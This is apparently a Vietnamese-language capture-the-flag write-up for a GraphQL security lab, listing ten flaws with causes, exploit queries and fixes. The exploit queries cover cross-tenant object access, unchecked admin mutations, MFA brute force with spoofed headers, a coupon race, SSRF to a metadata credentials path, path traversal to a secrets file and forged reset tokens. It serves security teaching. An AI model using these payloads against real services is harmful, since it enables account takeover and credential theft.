# L2 - Writeups

Chỉ đọc sau khi đã tự thử. Mỗi bài gồm nguyên nhân, exploit và cách sửa.

## 1. Project BOLA

Nguyên nhân: `project(id:)` chỉ kiểm tra đăng nhập, không kiểm tra project có thuộc org của viewer không.

```graphql
# login bob, rồi:
{ project(id: 2) { name secretNotes } }
# secretNotes: FLAG{cross_tenant_bola}
```

Cách sửa: load project rồi so `project.org_id` với `viewer.org_id`, hoặc dùng query có điều kiện tenant ở tầng DB.

## 2. BFLA trên admin mutation

Nguyên nhân: `adminSetFeatureFlag` gọi `requireAuth` nhưng không check role.

```graphql
mutation { adminSetFeatureFlag(name: "beta_dashboard", value: true) { flag } }
# FLAG{bfla_admin_mutation}
```

Cách sửa: check `viewer.role` ở resolver hoặc ở middleware cho toàn bộ namespace admin.

## 3. Field-level authorization

Nguyên nhân: `Organization.billingSecret` là field resolver riêng, không kiểm tra viewer có thuộc organization đó không. `User.organization` lại trả org của bất kỳ user nào.

```graphql
{ user(id: 1) { organization { name billingSecret } } }
# FLAG{nested_field_authorization}
```

Cách sửa: mọi field nhạy cảm phải tự kiểm tra authorization dựa trên viewer, không tin parent object.

## 4. Relay node enumeration

Nguyên nhân: `node(id:)` decode global id rồi trả object, không kiểm tra quyền.

```text
id = base64("Invoice:2") = SW52b2ljZToy
```

```graphql
{ node(id: "SW52b2ljZToy") { id ... on Invoice { amount memo } } }
# FLAG{relay_node_enumeration}
```

Cách sửa: trong resolver của từng type, kiểm tra quyền giống như query thường.

## 5. MFA brute force

Nguyên nhân: OTP 4 số, không lockout; rate limit đếm HTTP request và key theo `X-Forwarded-For` do client tự gửi.

```text
1. login alice/alice123 -> mfaToken
2. Gửi alias batch:
   mutation {
     a0000: verifyMfa(mfaToken: "...", otp: "0000") { token }
     a0001: verifyMfa(mfaToken: "...", otp: "0001") { token }
     ...
   }
3. Đổi X-Forwarded-For mỗi request để né rate limit.
4. me { inboxNote } -> FLAG{mfa_alias_batching}
```

Cách sửa: giới hạn attempt theo tài khoản, lockout, OTP dài hơn, key rate limit theo tài khoản thay vì header.

## 6. Race condition

Nguyên nhân: `redeemCoupon` đọc `redeemed`, chờ 150ms, rồi cộng tiền và đánh dấu. Nhiều request song song đều thấy coupon chưa dùng.

```text
Gửi 12 request redeemCoupon("WELCOME100") cùng lúc.
UPDATE users SET wallet_balance = wallet_balance + 100 chạy 12 lần.
{ walletUnlock } -> FLAG{race_condition_coupon}
```

Cách sửa: transaction với `SELECT ... FOR UPDATE`, hoặc `UPDATE coupons SET redeemed = true WHERE code = $1 AND redeemed = false` và chỉ cộng tiền khi update đó trả về 1 dòng.

## 7. SSRF

Nguyên nhân: `fetchUrl` fetch URL do người dùng nhập, không giới hạn đích.

```graphql
{ fetchUrl(url: "http://internal-api:9000/latest/meta-data/iam/security-credentials/seclab-role") }
# FLAG{ssrf_internal_metadata}
```

Cách sửa: allowlist domain, chặn IP nội bộ và metadata, dùng egress proxy.

## 8. Path traversal

Nguyên nhân: `downloadFile` (và `uploadFile`) dùng `path.join(UPLOADS_DIR, input)` mà không kiểm tra kết quả.

```graphql
mutation { downloadFile(path: "../secrets/secret.txt") }
# FLAG{upload_path_traversal}
```

Cách sửa: resolve path rồi kiểm tra nằm trong thư mục cho phép, hoặc đổi sang id file.

## 9. Reset token dự đoán được

Nguyên nhân: token reset là `md5(email)`, không random.

```text
requestPasswordReset(email: "admin@acme-saas.test")
token = md5("admin@acme-saas.test")
resetPassword(email: "admin@acme-saas.test", token: token, newPassword: "new-admin-pass-1")
login admin -> adminFlag -> FLAG{predictable_password_reset_token}
```

Cách sửa: token random đủ mạnh, lưu dạng hash, dùng một lần, hết hạn ngắn, không rò rỉ.

## 10. Mass assignment ở updateProfile

Nguyên nhân: resolver map mọi key của input vào cột DB, gồm `orgId`.

```graphql
mutation { updateProfile(input: { orgId: 2 }) { username } }
{ organization(id: 2) { privateData } }
# FLAG{mass_assignment_org_switch}
```

Cách sửa: allowlist field được sửa; tenant do server quyết định, không lấy từ input.
